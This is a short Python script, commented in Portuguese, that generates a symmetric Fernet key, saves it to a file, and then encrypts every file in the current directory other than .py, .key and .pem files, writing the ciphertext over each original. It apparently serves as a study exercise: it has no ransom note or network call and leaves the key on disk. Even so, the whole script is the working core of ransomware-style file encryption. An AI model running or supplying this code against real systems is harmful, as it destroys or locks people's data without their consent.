from pathlib import Path
from cryptography.fernet import Fernet

# Gerando chave simetrica
key_symm = Fernet.generate_key()
Path("key_symm.key").write_bytes(key_symm)

# Acessando pasta atual e listando itens
dir_atual = Path.cwd()

for arqs in dir_atual.iterdir():
	if arqs.is_file() and arqs.suffix not in (".py",".key",".pem"):
# Lendo arquivos em bytes e criptografando
		arq_bytes = arqs.read_bytes()
		cryp_data = Fernet(key_symm).encrypt(arq_bytes)
# Gravando arquivo criptografado sobre o arquivo original
		arq_cryp = arqs.write_bytes(cryp_data)
